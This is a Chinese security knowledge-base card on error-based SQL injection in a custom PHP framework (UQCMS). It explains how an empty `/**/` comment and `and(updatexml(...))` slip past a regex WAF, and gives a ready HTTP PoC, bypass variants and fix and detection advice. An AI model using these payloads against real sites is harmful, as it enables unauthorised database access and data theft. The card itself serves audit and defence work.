---
id: web-generic-sqli-custom-framework-query-unfiltered-empty-comment-updatexml
title: 自写框架 query() 未过滤 + 控制器 gid 直拼数字型 SQL：正则 WAF 用空注释 /**/ 作分隔、and(updatexml(...)) 避开比较符正则，报错回显数据库用户
type: scenario
domain: web
path: web/generic/sqli
technique: custom-framework-query-unfiltered-gid-empty-comment-updatexml
tags:
- web
- php
- sqli
- mysql
- error-based
- updatexml
- waf-bypass
- comment-bypass
- code-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1279
  verified_at: '2026-12-15T00:31:58+08:00'
  notes: 已对照原文与4张图片核对：db.class.php query() 无过滤、demo.class.php gid 直拼、StopAttack 正则 (\/\*.+?\*\/ 不吃 /**/，and/or 6字符窗口规则)、updatexml 回显 XPATH syntax error '~root@localhost~' 均一致；原文无受影响版本，未标注；未本机复跑。
url: /docs/web/generic/sqli/web-generic-sqli-custom-framework-query-unfiltered-empty-comment-updatexml/
draft: false
kb_aliases:
- 自写框架 SQL 注入
- query() 未过滤 调用点拼接
- get_one 拼接 gid
- 空注释 /**/ 绕过正则 WAF
- and(updatexml) 避开比较符正则
- updatexml 报错注入
- 数字型注入 空注释
- UQCMS SQL 注入
---

## 一句话结论

自写框架的核心 db 类 `query($sql)` 直接把 SQL 交给 mysqli 执行、没有任何过滤，控制器 `demo.class.php` 的 `index()` 又把 `$_GET['gid']` 原样拼进 `select * from uq_goods where id = <gid>` 的数字型条件；入口的正则黑名单 WAF 里注释规则写成 `\/\*.+?\*\/`（要求注释体内至少 1 个字符），用空注释 `/**/` 作数字与 `and` 的分隔符即可不命中，`and(updatexml(1,concat(0x7e,user(),0x7e),1))` 又在 `and` 后 6 字符内不含 `= < > in like`，避开 `\b(and|or)\b.{1,6}?(=|>|<|\bin\b|\blike\b)` 规则；MySQL 的 updatexml 报错被 `$conn->error` 回显为 `XPATH syntax error: '~root@localhost~'`，实现报错注入。

## 原理

- **审计路径（核心文件→调用点）**：自写框架核心代码在 `UQframework/`。`db.class.php` 中 `query($uq1)` 直接 `$this->conn->query($uq1)`，没有任何过滤；`add()` 对字段值做了 `addslashes`（且判断 `get_magic_quotes_gpc`），但 `get_one($uq1)` 只是对 `query()` 的薄封装、原样返回。全局搜索 `get_one(` 的调用点，在 `/home/controls/demo.class.php` 的 `index()` 中发现：
  `$uq0 = $_GET['gid'] ...; $uq1 = $this->db->get_one("select * from " . table('goods') . " where id = " . $uq0);`
  `gid` 未加引号、未做整型校验，直接拼进数字型 WHERE 条件，形成前台 SQL 注入（实际 SQL 为 `select * from uq_goods where id = <gid>`）。
- **应用的 WAF**：框架入口用 `StopAttack($uq7, $uq8, $uq9)` 对参数值和数组跑正则黑名单，命中即 `safe_error_msg()`。规则中包括 `\b(and|or)\b.{1,6}?(=|>|<|\bin\b|\blike\b)`、`\/\*.+?\*\/`、`<\s*script\b`、`\bEXEC\b`、`UNION.+?SELECT`、`UPDATE.+?SET`、`INSERT\s+INTO.+?VALUES`、`(SELECT|DELETE).+?FROM`、`(CREATE|ALTER|DROP|TRUNCATE)\s+(TABLE|DATABASE)` 等（另有一条 `\b(and|or)\b.+?(>|<|=...)` 的 `. +?` 变体）。
- **空注释绕过注释规则**：`\/\*.+?\*\/` 里的 `.+?` 要求 `/*` 与 `*/` 之间至少 1 个字符，而 `/**/` 中间为空，正则不命中；MySQL 把 `/**/` 当普通注释（等价空白），正好把数字 `2` 与 `and` 分开，无需空格。
- **避开 and/or 规则**：`\b(and|or)\b.{1,6}?(=|>|<|\bin\b|\blike\b)` 要求 `and/or` 之后 6 个字符内出现比较符或 ` in `/` like `。payload 写 `and(updatexml(1,concat(0x7e,user(),0x7e),1))`：`and` 后紧跟函数调用括号，6 字符内没有 `=`、`>`、`<`、` in `、` like `，规则不命中；SQL 里 `2 and(updatexml(...))` 是合法的布尔表达式。
- **报错回显**：`updatexml(1, concat(0x7e, user(), 0x7e), 1)` 把 XPath 参数设成非 XPath 语法，MySQL 抛 `XPATH syntax error: '~root@localhost~'`。应用的 query() 出错时 `echo $this->conn->error; echo '<br>'; echo $uq1 . '<br>';` 把数据库错误和 SQL 原文都回显到页面（原文截图可见两条重复 SQL 与 `XPATH syntax error: '~root@localhost~'`），从而可用 concat(0x7e, 子查询, 0x7e) 类似方式继续读数据。
- **边界**：需要 MySQL 的 updatexml 可用且应用回显数据库错误；若 WAF 规则把注释写成 `\/\*.*?\*\/`（允许空注释）或额外拦截 `and(`/`or(` 则本 payload 失效。原文也提到这类正则拦截下还可从变量覆盖、IP 地址、多次解码等方向寻找绕过，但未展开。

## 触发条件

- PHP + MySQL（mysqli）站点，自写框架的核心 query() 直接执行拼接 SQL，没有参数化或过滤。
- 控制器把 GET/POST 参数拼进数字型 SQL 条件（不加引号、不做 intval 强转），且该入口可未授权访问。
- 入口挂有正则黑名单 WAF：注释规则 `\/\*.+?\*\/` 拒绝空注释之外的内容但放过空注释；and/or 规则限定 6 字符窗口内出现比较符/in/like。
- 应用把 `$conn->error`（或异常 SQL）回显到响应页面。

## 利用步骤

1. 审计框架核心 `db.class.php`，确认 `query()` 无过滤、`get_one()` 只是包装、`add()` 才做 addslashes。
2. 全局搜索 `get_one(` 调用点，在前台 demo 控制器找到 `$_GET['gid']` 直接拼入 `where id = `，且无引号闭环（数字型）。
3. 构造 payload：`?gid=2/**/and(updatexml(1,concat(0x7e,user(),0x7e),1))`。
4. 响应出现 `XPATH syntax error: '~root@localhost~'`，确认注入成立；把 `user()` 换成 `database()`、`@@version`、或者子查询表达式即可继续取数据。
5. 原文提示该 WAF 还可从变量覆盖、IP 地址、多次解码等方向尝试其它绕过（未展开）。

## PoC

```
GET /index.php/demo/index/?gid=2/**/and(updatexml(1,concat(0x7e,user(),0x7e),1)) HTTP/1.1
Host: 127.0.0.1
```

响应（原文截图）含数据库报错与回显的完整 SQL：

```
XPATH syntax error: '~root@localhost~'
select * from uq_goods where id = 2/**/and(updatexml(1,concat(0x7e,user(),0x7e),1))
select * from uq_goods where id = 2/**/and(updatexml(1,concat(0x7e,user(),0x7e),1))
```

## 变体与关联

- **变体**：把 updatexml 换成 extractvalue、floor(rand(0)*2) 等其它报错函数；把 `and(...)` 换成 `or(...)`、`xor(...)` 等同样不跟比较符的布尔表达式；`/**/` 也可换成换行/其它 WAF 不认的空白（若规则没覆盖）。
- **同类**：正则 WAF 的规则缺陷——注释正则 `.+?` 不吃空注释、and/or 规则限定 6 字符窗口内跟比较符从而可放函数调用。
- **关联卡片**：[[web-generic-sqli-error-based-extraction]]、[[web-generic-sqli-waf-newline-keyword-split-hex]]、[[web-generic-sqli-nested-comment-space-bypass-backtick-table]]、[[web-generic-sqli-mysql-error-payload-syntax-mutation]]。
- **边界**：WAF 规则若改为 `\/\*.*?\*\/` 或拦截 `and(`/`or(`，需另换语法绕过；updatexml 报错注入要求 MySQL 与错误回显。

## 检测与防御

- **修复**：数字型参数一律 intval/强类型转换，或全程使用 prepared statement 参数化查询；不要依赖 addslashes。
- **WAF/审计**：注释匹配改为允许空内容（`\/\*.*?\*\/`），并把 `and/or` 后跟函数调用也纳入规则；关闭页面错误回显（display_errors=Off，`$conn->error` 只写日志）。
- **检测信号**：请求参数出现 `/**/`、`updatexml(`、`extractvalue(`、`and(` 等；响应出现 `XPATH syntax error` 等数据库报错与 SQL 回显。
